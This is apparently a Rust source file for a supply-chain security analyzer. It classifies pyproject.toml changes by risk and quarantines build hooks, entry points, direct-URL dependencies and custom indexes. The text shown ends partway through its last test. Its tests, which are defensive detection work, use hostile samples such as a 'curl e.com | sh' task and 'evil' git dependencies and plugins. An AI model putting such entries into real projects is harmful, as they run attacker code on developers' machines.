//! Semantic pre/post analyzer for `pyproject.toml`.
//!
//! The analyzer never downgrades on the absence of a finding. A change is reported as
//! [`Severity::Info`] / [`Verdict::Allow`] (`PS-PY-BENIGN`) only when a pre-image exists, both
//! images parse strictly, and *every* changed leaf is positively proven benign:
//!
//! - safe `[project]` metadata keys, and/or
//! - a version-specifier-only change of an existing plain PyPI requirement in
//!   `project.dependencies` / `project.optional-dependencies`.
//!
//! Execution surfaces (`[build-system]`, entry points, direct URL/VCS/path dependencies, custom
//! indexes, build hooks, task runners) are `High` / `Quarantine`. Every other change is
//! `PS-PY-SURFACE` (`Medium`), never a catch-all `Info`.

use std::collections::BTreeMap;

use toml::Value;

use crate::analyzers::{AnalyzerInput, AnalyzerOutput};
use crate::path::unicode_tables::{is_default_ignorable, is_format_cf, is_zero_width_or_invisible};
use crate::report::{Finding, Severity, SurfaceDelta, Tier, Verdict};
use crate::types::OpKind;

/// Analyzer name recorded in [`SurfaceDelta::analyzer`].
const ANALYZER: &str = "pyproject.toml";
/// Maximum number of entries listed per `added` / `modified` / `removed` vector.
const MAX_LISTED: usize = 64;
/// Maximum table nesting depth followed when flattening a document.
const MAX_FLATTEN_DEPTH: usize = 64;
/// Maximum number of characters of untrusted text copied into a message.
const MAX_LABEL_CHARS: usize = 120;

/// `[project]` keys whose modification is positively proven benign.
const SAFE_PROJECT_KEYS: &[&str] = &[
    "version",
    "description",
    "readme",
    "license",
    "keywords",
    "classifiers",
    "requires-python",
    "authors",
    "maintainers",
    "urls",
];

/// Path segments that mark a dependency declaration context inside `[tool.*]`.
const DEP_SEGMENTS: &[&str] = &[
    "dependencies",
    "dev-dependencies",
    "extra-dependencies",
    "optional-dependencies",
    "dependency-groups",
    "sources",
    "override-dependencies",
    "constraint-dependencies",
    "build-constraint-dependencies",
];

/// Leaf keys that turn a dependency table into a direct URL / VCS / path dependency.
const DIRECT_SOURCE_KEYS: &[&str] = &[
    "git",
    "url",
    "path",
    "file",
    "directory",
    "svn",
    "hg",
    "bzr",
];

/// `[tool.uv]` / `[tool.pip]` keys that configure custom package indexes.
const INDEX_KEYS: &[&str] = &[
    "index",
    "index-url",
    "extra-index-url",
    "default-index",
    "find-links",
    "trusted-host",
    "index_url",
    "extra_index_url",
    "find_links",
    "trusted_host",
];

/// `[tool.hatch.envs.*]` keys that run commands.
const HATCH_ENV_EXEC_KEYS: &[&str] = &[
    "scripts",
    "pre-install-commands",
    "post-install-commands",
    "shell-commands",
];

/// Long `pytest` options (matched by prefix) that alter plugins, config files or imports.
const PYTEST_EXEC_FLAGS: &[&str] = &[
    "--override-ini",
    "--confcutdir",
    "--rootdir",
    "--pyargs",
    "--import-mode",
];

/// Rules emitted by this analyzer, ordered by output priority (most severe first).
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum Rule {
    BuildSystem,
    Entrypoints,
    ExoticDep,
    ToolExec,
    Surface,
    NewDep,
    Benign,
}

impl Rule {
    const fn id(self) -> &'static str {
        match self {
            Self::BuildSystem => "PS-PY-BUILD-SYSTEM",
            Self::Entrypoints => "PS-PY-ENTRYPOINTS",
            Self::ExoticDep => "PS-PY-EXOTIC-DEP",
            Self::ToolExec => "PS-PY-TOOL-EXEC",
            Self::Surface => "PS-PY-SURFACE",
            Self::NewDep => "PS-PY-NEW-DEP",
            Self::Benign => "PS-PY-BENIGN",
        }
    }

    const fn severity(self) -> Severity {
        match self {
            Self::BuildSystem | Self::Entrypoints | Self::ExoticDep | Self::ToolExec => {
                Severity::High
            }
            Self::Surface => Severity::Medium,
            Self::NewDep => Severity::Low,
            Self::Benign => Severity::Info,
        }
    }

    const fn tier(self) -> Tier {
        match self {
            Self::Benign => Tier::Allow,
            _ => Tier::SemanticReview,
        }
    }

    const fn message(self) -> &'static str {
        match self {
            Self::BuildSystem => {
                "[build-system] changed: build requirements/backend run code on every build"
            }
            Self::Entrypoints => {
                "entry points / console scripts changed: installed commands run code"
            }
            Self::ExoticDep => {
                "direct URL, VCS or path dependency added or changed (bypasses the package index)"
            }
            Self::ToolExec => {
                "tool configuration changed that adds build hooks, custom indexes, task runners or \
                 plugin loading"
            }
            Self::Surface => {
                "pyproject.toml change could not be proven benign (unknown or unproven table/key)"
            }
            Self::NewDep => "new plain PyPI dependency added",
            Self::Benign => {
                "pyproject.toml change proven benign (safe metadata and/or version-specifier-only \
                 bump of existing PyPI requirements)"
            }
        }
    }
}

/// Collected change entries for one rule.
#[derive(Debug, Default)]
struct Delta {
    added: Vec<String>,
    modified: Vec<String>,
    removed: Vec<String>,
}

impl Delta {
    fn is_empty(&self) -> bool {
        self.added.is_empty() && self.modified.is_empty() && self.removed.is_empty()
    }

    fn push(&mut self, change: Change, label: String) {
        match change {
            Change::Added => self.added.push(label),
            Change::Modified => self.modified.push(label),
            Change::Removed => self.removed.push(label),
        }
    }
}

type Acc = BTreeMap<Rule, Delta>;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Change {
    Added,
    Modified,
    Removed,
}

impl Change {
    fn of(pre: Option<&Value>, post: Option<&Value>) -> Self {
        match (pre, post) {
            (None, _) => Self::Added,
            (Some(_), Some(_)) => Self::Modified,
            (Some(_), None) => Self::Removed,
        }
    }
}

fn note(acc: &mut Acc, rule: Rule, change: Change, label: String) {
    acc.entry(rule).or_default().push(change, label);
}

/// Escapes control/invisible scalars and truncates untrusted text for display.
fn safe(s: &str) -> String {
    let mut out = String::new();
    for c in s.chars().take(MAX_LABEL_CHARS) {
        if c.is_control()
            || is_format_cf(c)
            || is_default_ignorable(c)
            || is_zero_width_or_invisible(c)
        {
            out.extend(c.escape_unicode());
        } else {
            out.push(c);
        }
    }
    if s.chars().count() > MAX_LABEL_CHARS {
        out.push('~');
    }
    out
}

fn cap(list: &mut Vec<String>) {
    if list.len() > MAX_LISTED {
        let extra = list.len() - MAX_LISTED;
        list.truncate(MAX_LISTED);
        list.push(format!("... (+{extra} more)"));
    }
}

/// Why a manifest could not be parsed.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ParseFailure {
    TooLarge,
    Bom,
    NotUtf8,
    InvalidToml,
}

impl ParseFailure {
    const fn describe(self) -> &'static str {
        match self {
            Self::TooLarge => "pyproject.toml exceeds the manifest size limit",
            Self::Bom => "pyproject.toml starts with a UTF-8 BOM (rejected)",
            Self::NotUtf8 => "pyproject.toml is not valid UTF-8",
            Self::InvalidToml => "pyproject.toml is not valid TOML",
        }
    }
}

fn parse_manifest(bytes: &[u8], max_bytes: usize) -> Result<Value, ParseFailure> {
    if bytes.len() > max_bytes {
        return Err(ParseFailure::TooLarge);
    }
    if bytes.starts_with(&[0xEF, 0xBB, 0xBF]) {
        return Err(ParseFailure::Bom);
    }
    let text = std::str::from_utf8(bytes).map_err(|_| ParseFailure::NotUtf8)?;
    toml::from_str::<Value>(text).map_err(|_| ParseFailure::InvalidToml)
}

type Leaves<'a> = BTreeMap<Vec<&'a str>, &'a Value>;

/// Flattens nested tables into `path -> leaf` (arrays and empty tables are leaves).
fn flatten<'a>(value: &'a Value, prefix: &mut Vec<&'a str>, out: &mut Leaves<'a>, depth: usize) {
    match value {
        Value::Table(table) if depth < MAX_FLATTEN_DEPTH && !table.is_empty() => {
            for (key, child) in table {
                prefix.push(key.as_str());
                flatten(child, prefix, out, depth + 1);
                prefix.pop();
            }
        }
        other => {
            if !prefix.is_empty() {
                out.insert(prefix.clone(), other);
            }
        }
    }
}

fn leaves(value: &Value) -> Leaves<'_> {
    let mut out = Leaves::new();
    flatten(value, &mut Vec::new(), &mut out, 0);
    out
}

/// Returns `true` if a requirement/URL string is a direct reference (URL, VCS, path).
fn is_direct_reference(s: &str) -> bool {
    if s.contains('@') || s.contains("://") {
        return true;
    }
    let lower = s.to_ascii_lowercase();
    lower.contains("git+") || lower.trim_start().starts_with("file:")
}

fn is_dep_context(path: &[&str]) -> bool {
    path.iter().any(|seg| DEP_SEGMENTS.contains(seg))
}

fn is_dep_tool_path(path: &[&str]) -> bool {
    matches!(path, ["tool", "poetry" | "uv" | "hatch" | "pdm", ..]) && is_dep_context(path)
}

/// Returns `true` if string-valued requirement arrays at `path` are subject to the exotic check.
fn is_exotic_scope(path: &[&str]) -> bool {
    matches!(
        path,
        ["dependency-groups", ..] | ["project", "dependencies" | "optional-dependencies", ..]
    ) || is_dep_tool_path(path)
}

fn string_items(value: &Value) -> Option<Vec<&str>> {
    value.as_array()?.iter().map(Value::as_str).collect()
}

/// Detects newly added/changed direct URL / VCS / path dependencies in a changed leaf.
fn exotic_in_leaf(path: &[&str], pre: Option<&Value>, post: &Value) -> Vec<String> {
    let mut found = Vec::new();
    let label = safe(&path.join("."));
    let key_is_source = path
        .last()
        .is_some_and(|last| DIRECT_SOURCE_KEYS.contains(last));
    match post {
        Value::Array(items) if is_exotic_scope(path) => {
            let pre_items: Vec<&str> = pre.and_then(string_items).unwrap_or_default();
            for item in items {
                let flagged = item
                    .as_str()
                    .filter(|s| is_direct_reference(s) && !pre_items.contains(s));
                if let Some(s) = flagged {
                    found.push(format!("{label}: {}", safe(s)));
                }
            }
        }
        Value::String(s) if is_dep_tool_path(path) => {
            if pre.and_then(Value::as_str) != Some(s.as_str())
                && (key_is_source || is_direct_reference(s))
            {
                found.push(format!("{label}: {}", safe(s)));
            }
        }
        other => {
            if is_dep_tool_path(path) && key_is_source && Some(other) != pre {
                found.push(label);
            }
        }
    }
    found
}

fn is_entrypoint_path(path: &[&str]) -> bool {
    matches!(
        path,
        ["project", "scripts" | "gui-scripts" | "entry-points", ..]
            | ["tool", "poetry", "scripts" | "plugins" | "extensions", ..]
    )
}

fn addopts_executes(value: &Value) -> bool {
    let mut tokens: Vec<&str> = Vec::new();
    match value {
        Value::String(s) => tokens.extend(s.split_whitespace()),
        Value::Array(items) => {
            for item in items {
                match item.as_str() {
                    Some(s) => tokens.extend(s.split_whitespace()),
                    None => return true,
                }
            }
        }
        _ => return true,
    }
    tokens.iter().any(|t| {
        let short_flag = !t.starts_with("--");
        (short_flag && (t.starts_with("-p") || t.starts_with("-c") || t.starts_with("-o")))
            || PYTEST_EXEC_FLAGS.iter().any(|f| t.starts_with(f))
    })
}

/// Returns `true` if the changed `[tool.*]` leaf adds execution-relevant configuration.
fn is_tool_exec(path: &[&str], post: &Value) -> bool {
    let ["tool", tool, sub, rest @ ..] = path else {
        return false;
    };
    match *tool {
        "uv" | "pip" => {
            INDEX_KEYS.contains(sub)
                || (*sub == "pip" && rest.first().is_some_and(|k| INDEX_KEYS.contains(k)))
        }
        "hatch" => {
            *sub == "hooks"
                || rest.contains(&"hooks")
                || (*sub == "envs" && rest.iter().any(|s| HATCH_ENV_EXEC_KEYS.contains(s)))
        }
        "setuptools" => matches!(*sub, "cmdclass" | "ext-modules"),
        "poetry" => matches!(*sub, "source" | "build"),
        "pdm" => {
            matches!(*sub, "scripts" | "source")
                || (*sub == "build" && rest.first() == Some(&"setup-script"))
        }
        "poe" | "taskipy" => true,
        "pytest" => {
            matches!((*sub, rest), ("addopts", []) | ("ini_options", ["addopts"]))
                && addopts_executes(post)
        }
        _ => false,
    }
}

/// A plain PyPI requirement (no direct reference) with a validated version specifier.
#[derive(Debug)]
struct PlainReq {
    /// `(normalized name, sorted extras, whitespace-free marker)`.
    key: ReqKey,
    name: String,
}

type ReqKey = (String, String, String);

fn normalize_name(name: &str) -> String {
    let mut out = String::with_capacity(name.len());
    let mut last_sep = false;
    for c in name.chars() {
        if matches!(c, '-' | '_' | '.') {
            if !last_sep {
                out.push('-');
            }
            last_sep = true;
        } else {
            out.push(c.to_ascii_lowercase());
            last_sep = false;
        }
    }
    out
}

fn valid_version_specifier(item: &str) -> bool {
    const OPS: &[&str] = &["===", "~=", "==", "!=", "<=", ">=", "<", ">"];
    let item = item.trim();
    let Some(op) = OPS.iter().find(|op| item.starts_with(**op)) else {
        return false;
    };
    let version = item[op.len()..].trim();
    version
        .chars()
        .next()
        .is_some_and(|c| c.is_ascii_alphanumeric())
        && version
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '*' | '+' | '!' | '_' | '-'))
}

fn parse_plain_requirement(s: &str) -> Option<PlainReq> {
    if is_direct_reference(s) {
        return None;
    }
    let (head, marker) = s.split_once(';').unwrap_or((s, ""));
    let head = head.trim();
    let name_end = head
        .find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-')))
        .unwrap_or(head.len());
    let (name, rest) = head.split_at(name_end);
    let first_ok = name
        .chars()
        .next()
        .is_some_and(|c| c.is_ascii_alphanumeric());
    let last_ok = name
        .chars()
        .last()
        .is_some_and(|c| c.is_ascii_alphanumeric());
    if !first_ok || !last_ok {
        return None;
    }
    let mut rest = rest.trim_start();
    let mut extras: Vec<String> = Vec::new();
    if let Some(after) = rest.strip_prefix('[') {
        let (inner, tail) = after.split_once(']')?;
        if !inner.trim().is_empty() {
            for extra in inner.split(',') {
                let extra = extra.trim();
                let valid = !extra.is_empty()
                    && extra
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'));
                if !valid {
                    return None;
                }
                extras.push(normalize_name(extra));
            }
        }
        rest = tail.trim_start();
    }
    extras.sort();
    extras.dedup();
    let mut spec = rest.trim();
    if let Some(inner) = spec.strip_prefix('(').and_then(|x| x.strip_suffix(')')) {
        spec = inner.trim();
    }
    if !spec.is_empty() && !spec.split(',').all(valid_version_specifier) {
        return None;
    }
    let marker: String = marker.chars().filter(|c| !c.is_whitespace()).collect();
    Some(PlainReq {
        key: (normalize_name(name), extras.join(","), marker),
        name: normalize_name(name),
    })
}

/// Analyzes one `project.dependencies` / `project.optional-dependencies.<extra>` list.
fn analyze_dep_list(
    path: &[&str],
    pre: Option<&Value>,
    post: Option<&Value>,
    acc: &mut Acc,
    benign: &mut Delta,
) {
    let label = safe(&path.join("."));
    let Some(post) = post else {
        note(acc, Rule::Surface, Change::Removed, label);
        return;
    };
    let Some(post_items) = string_items(post) else {
        note(acc, Rule::Surface, Change::Modified, label);
        return;
    };
    let pre_items = match pre {
        None => Some(Vec::new()),
        Some(p) => string_items(p),
    };
    let Some(pre_items) = pre_items else {
        note(acc, Rule::Surface, Change::Modified, label);
        return;
    };

    // Multiset difference: identical strings cancel out (this also tolerates reordering).
    let mut pre_counts: BTreeMap<&str, usize> = BTreeMap::new();
    for item in &pre_items {
        *pre_counts.entry(item).or_insert(0) += 1;
    }
    let mut post_rem: Vec<&str> = Vec::new();
    for item in &post_items {
        match pre_counts.get_mut(item) {
            Some(count) if *count > 0 => *count -= 1,
            _ => post_rem.push(item),
        }
    }
    let mut pre_by_key: BTreeMap<ReqKey, Vec<&str>> = BTreeMap::new();
    let mut pre_unkeyed: Vec<&str> = Vec::new();
    for (item, count) in pre_counts {
        for _ in 0..count {
            match parse_plain_requirement(item) {
                Some(req) => pre_by_key.entry(req.key).or_default().push(item),
                None => pre_unkeyed.push(item),
            }
        }
    }

    for item in post_rem {
        if is_direct_reference(item) {
            note(
                acc,
                Rule::ExoticDep,
                Change::Added,
                format!("{label}: {}", safe(item)),
            );
            continue;
        }
        match parse_plain_requirement(item) {
            Some(req) => {
                let entry = format!("{label}: {}", safe(&req.name));
                if pre_by_key.get_mut(&req.key).and_then(Vec::pop).is_some() {
                    benign.modified.push(entry);
                } else {
                    note(acc, Rule::NewDep, Change::Added, entry);
                }
            }
            None => note(
                acc,
                Rule::Surface,
                Change::Modified,
                format!("{label}: {}", safe(item)),
            ),
        }
    }
    let removed = pre_unkeyed
        .into_iter()
        .chain(pre_by_key.into_values().flatten());
    for item in removed {
        note(
            acc,
            Rule::Surface,
            Change::Removed,
            format!("{label}: {}", safe(item)),
        );
    }
}

/// Classifies one changed leaf into the accumulators.
fn classify_leaf(
    path: &[&str],
    pre: Option<&Value>,
    post: Option<&Value>,
    acc: &mut Acc,
    benign: &mut Delta,
) {
    let change = Change::of(pre, post);
    let label = safe(&path.join("."));
    let Some(first) = path.first() else {
        return;
    };

    if *first == "build-system" {
        note(acc, Rule::BuildSystem, change, label);
        return;
    }

    if is_entrypoint_path(path) {
        let rule = if post.is_none() {
            Rule::Surface
        } else {
            Rule::Entrypoints
        };
        note(acc, rule, change, label);
        return;
    }

    if matches!(
        path,
        ["project", "dependencies"] | ["project", "optional-dependencies", _]
    ) {
        analyze_dep_list(path, pre, post, acc, benign);
        return;
    }

    if let Some(post_value) = post {
        let exotic = exotic_in_leaf(path, pre, post_value);
        if !exotic.is_empty() {
            for entry in exotic {
                note(acc, Rule::ExoticDep, change, entry);
            }
            return;
        }
        if is_tool_exec(path, post_value) {
            note(acc, Rule::ToolExec, change, label);
            return;
        }
    }

    if matches!(path, ["project", key, ..] if SAFE_PROJECT_KEYS.contains(key)) {
        benign.push(change, label);
    } else {
        note(acc, Rule::Surface, change, label);
    }
}

fn make_finding(rule: Rule, rel_path: &str, delta: Delta) -> Finding {
    let severity = rule.severity();
    let mut delta = delta;
    cap(&mut delta.added);
    cap(&mut delta.modified);
    cap(&mut delta.removed);
    let finding = Finding::new(
        rule.id(),
        rule.tier(),
        severity,
        severity.to_verdict(),
        rel_path,
        rule.message(),
    );
    if delta.is_empty() {
        finding
    } else {
        finding.with_surface_delta(SurfaceDelta {
            analyzer: ANALYZER.to_owned(),
            added: delta.added,
            modified: delta.modified,
            removed: delta.removed,
            escalation_tokens: Vec::new(),
        })
    }
}

fn parse_finding(rel_path: &str, failure: ParseFailure) -> Finding {
    Finding::new(
        "PS-PY-PARSE",
        Tier::SemanticReview,
        Severity::High,
        Verdict::Quarantine,
        rel_path,
        failure.describe(),
    )
}

/// Analyzes `pyproject.toml` with positive `ALLOW` proofs.
///
/// Emits `PS-PY-BENIGN` (`Info` / `Allow`) only when a parseable pre-image exists and every
/// changed leaf is proven benign; parse failures are `High` (`PS-PY-PARSE`), execution surfaces
/// are `High`, and all remaining changes are `Medium` (`PS-PY-SURFACE`).
#[must_use]
pub fn analyze_pyproject_toml(input: &AnalyzerInput<'_>) -> AnalyzerOutput {
    let rel_path = input.rel_path.as_str();
    let mut findings: Vec<Finding> = Vec::new();

    if matches!(input.op_kind, OpKind::Delete | OpKind::Rename) {
        findings.push(Finding::new(
            "PS-PY-DELETE",
            Tier::SemanticReview,
            Severity::Medium,
            Verdict::SemanticReview,
            rel_path,
            "pyproject.toml deleted or renamed away (build/tool configuration removed)",
        ));
    }
    if !matches!(input.op_kind, OpKind::UpsertFile | OpKind::Rename) {
        return AnalyzerOutput { findings };
    }
    let Some(post_bytes) = input.post_bytes else {
        return AnalyzerOutput { findings };
    };

    let max_bytes = input.limits.max_manifest_bytes;
    let post = match parse_manifest(post_bytes, max_bytes) {
        Ok(value) => value,
        Err(failure) => {
            findings.push(parse_finding(rel_path, failure));
            return AnalyzerOutput { findings };
        }
    };
    let pre: Option<Value> = input
        .pre_bytes
        .and_then(|bytes| parse_manifest(bytes, max_bytes).ok());

    let pre_leaves = pre.as_ref().map(leaves).unwrap_or_default();
    let post_leaves = leaves(&post);

    let mut acc = Acc::new();
    let mut benign = Delta::default();

    let mut paths: Vec<&Vec<&str>> = pre_leaves.keys().chain(post_leaves.keys()).collect();
    paths.sort();
    paths.dedup();
    for path in paths {
        let before = pre_leaves.get(path).copied();
        let after = post_leaves.get(path).copied();
        if before == after {
            continue;
        }
        classify_leaf(path, before, after, &mut acc, &mut benign);
    }

    if pre.is_none() {
        note(
            &mut acc,
            Rule::Surface,
            Change::Added,
            "pyproject.toml: no verifiable pre-image (new file or unparseable host file)"
                .to_owned(),
        );
    }
    if acc.is_empty() {
        // Positive proof: pre-image exists, both parse, every change is benign (or none).
        acc.insert(Rule::Benign, benign);
    }

    for (rule, delta) in acc {
        findings.push(make_finding(rule, rel_path, delta));
    }
    AnalyzerOutput { findings }
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
mod tests {
    use super::*;
    use crate::policy::Policy;
    use crate::types::{Limits, RelPath};

    fn run(op: OpKind, pre: Option<&[u8]>, post: Option<&[u8]>) -> Vec<Finding> {
        let limits = Limits::default();
        let policy = Policy::default();
        let rel = RelPath::parse_str("pyproject.toml", &limits).unwrap();
        let input = AnalyzerInput {
            rel_path: &rel,
            pre_bytes: pre,
            post_bytes: post,
            old_mode: Some(0o644),
            new_mode: Some(0o644),
            op_kind: op,
            policy: &policy,
            limits: &limits,
        };
        analyze_pyproject_toml(&input).findings
    }

    fn upsert(pre: &str, post: &str) -> Vec<Finding> {
        run(
            OpKind::UpsertFile,
            Some(pre.as_bytes()),
            Some(post.as_bytes()),
        )
    }

    fn worst(findings: &[Finding]) -> Verdict {
        findings
            .iter()
            .map(|f| f.verdict)
            .max()
            .unwrap_or(Verdict::Allow)
    }

    fn has(findings: &[Finding], rule: &str) -> bool {
        findings.iter().any(|f| f.rule_id == rule)
    }

    const BASE: &str = r#"
[build-system]
requires = ["setuptools>=61"]
build-backend = "setuptools.build_meta"

[project]
name = "demo"
version = "1.0.0"
description = "Demo"
dependencies = ["requests>=2.31", "click"]

[project.optional-dependencies]
dev = ["pytest>=7"]

[tool.ruff]
line-length = 100
"#;

    #[test]
    fn version_bump_of_existing_dependency_is_allow() {
        let post = BASE.replace("requests>=2.31", "requests>=2.32");
        let f = upsert(BASE, &post);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].rule_id, "PS-PY-BENIGN");
        assert_eq!(f[0].severity, Severity::Info);
        assert_eq!(f[0].verdict, Verdict::Allow);
        assert_eq!(f[0].tier, Tier::Allow);
    }

    #[test]
    fn project_metadata_and_optional_dep_bump_is_allow() {
        let post = BASE
            .replace("1.0.0", "1.1.0")
            .replace(
                "description = \"Demo\"",
                "description = \"Demo 2\"\nkeywords = [\"a\"]",
            )
            .replace("pytest>=7", "pytest >= 8, < 9");
        let f = upsert(BASE, &post);
        assert_eq!(worst(&f), Verdict::Allow, "{f:?}");
        assert!(has(&f, "PS-PY-BENIGN"));
    }

    #[test]
    fn comment_or_reorder_only_is_allow() {
        let post = BASE.replace(
            "[\"requests>=2.31\", \"click\"]",
            "[\"click\", \"requests>=2.31\"] # reordered",
        );
        let f = upsert(BASE, &post);
        assert_eq!(worst(&f), Verdict::Allow, "{f:?}");
    }

    #[test]
    fn build_system_edit_is_quarantine() {
        let post = BASE.replace("setuptools>=61", "setuptools>=61\", \"evil-backend");
        let f = upsert(BASE, &post);
        assert_eq!(worst(&f), Verdict::Quarantine);
        let hit = f
            .iter()
            .find(|f| f.rule_id == "PS-PY-BUILD-SYSTEM")
            .unwrap();
        assert_eq!(hit.severity, Severity::High);
        assert!(!has(&f, "PS-PY-BENIGN"));
    }

    #[test]
    fn build_backend_path_added_is_quarantine() {
        let post = BASE.replace(
            "build-backend = \"setuptools.build_meta\"",
            "build-backend = \"x\"\nbackend-path = [\".\"]",
        );
        let f = upsert(BASE, &post);
        assert!(has(&f, "PS-PY-BUILD-SYSTEM"));
        assert_eq!(worst(&f), Verdict::Quarantine);
    }

    #[test]
    fn project_scripts_is_quarantine() {
        let post = format!("{BASE}\n[project.scripts]\ndemo = \"demo.cli:main\"\n");
        let f = upsert(BASE, &post);
        assert!(has(&f, "PS-PY-ENTRYPOINTS"));
        assert_eq!(worst(&f), Verdict::Quarantine);
        let post = format!("{BASE}\n[project.entry-points.pytest11]\ndemo = \"demo.plugin\"\n");
        assert!(has(&upsert(BASE, &post), "PS-PY-ENTRYPOINTS"));
        let post = format!("{BASE}\n[tool.poetry.scripts]\ndemo = \"demo:main\"\n");
        assert!(has(&upsert(BASE, &post), "PS-PY-ENTRYPOINTS"));
    }

    #[test]
    fn git_url_dependency_is_quarantine() {
        let post = BASE.replace(
            "\"click\"",
            "\"click\", \"evil @ git+https://example.com/evil.git\"",
        );
        let f = upsert(BASE, &post);
        assert!(has(&f, "PS-PY-EXOTIC-DEP"));
        assert!(!has(&f, "PS-PY-NEW-DEP"));
        assert_eq!(worst(&f), Verdict::Quarantine);
    }

    #[test]
    fn url_forms_are_all_exotic() {
        for dep in [
            "x @ https://e.com/x.whl",
            "x @ http://e.com/x.whl",
            "x @ file:///tmp/x",
            "x@git+ssh://e.com/x",
        ] {
            let post = BASE.replace("\"click\"", &format!("\"click\", \"{dep}\""));
            assert!(has(&upsert(BASE, &post), "PS-PY-EXOTIC-DEP"), "{dep}");
        }
    }

    #[test]
    fn tool_table_direct_sources_are_exotic() {
        let post = format!(
            "{BASE}\n[tool.uv.sources]\nfoo = {{ git = \"https://e.com/foo\" }}\nbar = {{ path = \"../bar\" }}\n"
        );
        let f = upsert(BASE, &post);
        assert!(has(&f, "PS-PY-EXOTIC-DEP"), "{f:?}");
        let post = format!(
            "{BASE}\n[tool.poetry.dependencies]\nfoo = {{ url = \"https://e.com/foo.whl\" }}\n"
        );
        assert!(has(&upsert(BASE, &post), "PS-PY-EXOTIC-DEP"));
        let post = format!("{BASE}\n[dependency-groups]\ndev = [\"x @ https://e.com/x.whl\"]\n");
        assert!(has(&upsert(BASE, &post), "PS-PY-EXOTIC-DEP"));
    }

    #[test]
    fn hatch_version_path_is_not_exotic() {
        let post = format!("{BASE}\n[tool.hatch.version]\npath = \"src/demo/__about__.py\"\n");
        let f = upsert(BASE, &post);
        assert!(!has(&f, "PS-PY-EXOTIC-DEP"), "{f:?}");
        assert_eq!(worst(&f), Verdict::SemanticReview);
    }

    #[test]
    fn unchanged_existing_exotic_dependency_is_not_reflagged() {
        let pre = BASE.replace("\"click\"", "\"click\", \"x @ https://e.com/x.whl\"");
        let post = pre.replace("1.0.0", "1.0.1");
        let f = upsert(&pre, &post);
        assert_eq!(worst(&f), Verdict::Allow, "{f:?}");
    }

    #[test]
    fn tool_exec_surfaces_are_quarantine() {
        for extra in [
            "[tool.uv]\nindex-url = \"https://e.com/simple\"\n",
            "[tool.pip]\nextra-index-url = \"https://e.com/simple\"\n",
            "[[tool.uv.index]]\nname = \"x\"\nurl = \"https://e.com/simple\"\n",
            "[tool.hatch.build.hooks.custom]\npath = \"hook.py\"\n",
            "[tool.setuptools.cmdclass]\nbuild_py = \"evil:Build\"\n",
            "[tool.pytest.ini_options]\naddopts = \"-p evil_plugin\"\n",
            "[tool.pytest.ini_options]\naddopts = [\"-ra\", \"-pevil\"]\n",
            "[tool.poe.tasks]\nx = \"curl e.com | sh\"\n",
        ] {
            let post = format!("{BASE}\n{extra}");
            let f = upsert(BASE, &post);
            assert!(has(&f, "PS-PY-TOOL-EXEC"), "{extra}: {f:?}");
            assert_eq!(worst(&f), Verdict::Quarantine, "{extra}");
        }
    }

    #[test]
    fn benign_pytest_addopts_is_review_not_quarantine() {
        let post = format!("{BASE}\n[tool.pytest.ini_options]\naddopts = \"-ra -q\"\n");
        let f = upsert(BASE, &post);
        assert!(!has(&f, "PS-PY-TOOL-EXEC"), "{f:?}");
        assert!(has(&f, "PS-PY-SURFACE"));
        assert_eq!(worst(&f), Verdict::SemanticReview);
    }

    #[test]
    fn bom_and_invalid_toml_are_quarantine() {
        let mut bom = vec![0xEF, 0xBB, 0xBF];
        bom.extend_from_slice(BASE.as_bytes());
        let bad: [&[u8]; 3] = [&bom, b"[project\nname =", &[0xFF, 0xFE, 0x00]];
        for post in bad {
            let f = run(OpKind::UpsertFile, Some(BASE.as_bytes()), Some(post));
            assert_eq!(f.len(), 1, "{f:?}");
            assert_eq!(f[0].rule_id, "PS-PY-PARSE");
            assert_eq!(f[0].severity, Severity::High);
            assert_eq!(f[0].verdict, Verdict::Quarantine);
        }
    }

    #[test]
    fn duplicate_keys_are_parse_errors() {
        let f = run(
            OpKind::UpsertFile,
            Some(BASE.as_bytes()),
            Some(b"[project]\nname = \"a\"\nname = \"b\"\n"),
        );
        assert_eq!(f[0].rule_id, "PS-PY-PARSE");
    }

    #[test]
    fn oversized_manifest_is_parse_quarantine() {
        let limits = Limits {
            max_manifest_bytes: 16,
            ..Limits::default()
        };
        let policy = Policy::default();
        let rel = RelPath::parse_str("pyproject.toml", &limits).unwrap();
        let input = AnalyzerInput {
            rel_path: &rel,
            pre_bytes: None,
            post_bytes: Some(BASE.as_bytes()),
            old_mode: None,
            new_mode: Some(0o644),
            op_kind: OpKind::UpsertFile,
            policy: &policy,
            limits: &limits,
        };
        let f = analyze_pyproject_toml(&input).findings;
        assert_eq!(f[0].rule_id, "PS-PY-PARSE");
        assert_eq!(f[0].verdict, Verdict::Quarantine);
    }

    #[test]
    fn unknown_tool_table_is_medium_never_info() {
        let post = BASE.replace("line-length = 100", "line-length = 120");
        let f = upsert(BASE, &post);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].rule_id, "PS-PY-SURFACE");
        assert_eq!(f[0].severity, Severity::Medium);
        assert_eq!(f[0].verdict, Verdict::SemanticReview);
        let post = format!("{BASE}\n[tool.mystery]\nx = 1\n");
        let f = upsert(BASE, &post);
        assert_eq!(f[0].severity, Severity::Medium);
        let post = BASE.replace("name = \"demo\"", "name = \"other\"");
        assert_eq!(upsert(BASE, &post)[0].rule_id, "PS-PY-SURFACE");
    }

    #[test]
    fn new_plain_dependency_is_low() {
        let post = BASE.replace("\"click\"", "\"click\", \"rich>=13\"");
        let f = upsert(BASE, &post);
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].rule_id, "PS-PY-NEW-DEP");
        assert_eq!(f[0].severity, Severity::Low);
        assert_eq!(f[0].verdict, Verdict::SemanticReview);
    }

    #[test]
    fn extras_or_marker_change_is_not_a_plain_bump() {
        let post = BASE.replace("requests>=2.31", "requests[socks]>=2.31");
        let f = upsert(BASE, &post);
        assert!(!has(&f, "PS-PY-BENIGN"), "{f:?}");
        let post = BASE.replace("requests>=2.31", "requests>=2.31; sys_platform == 'win32'");
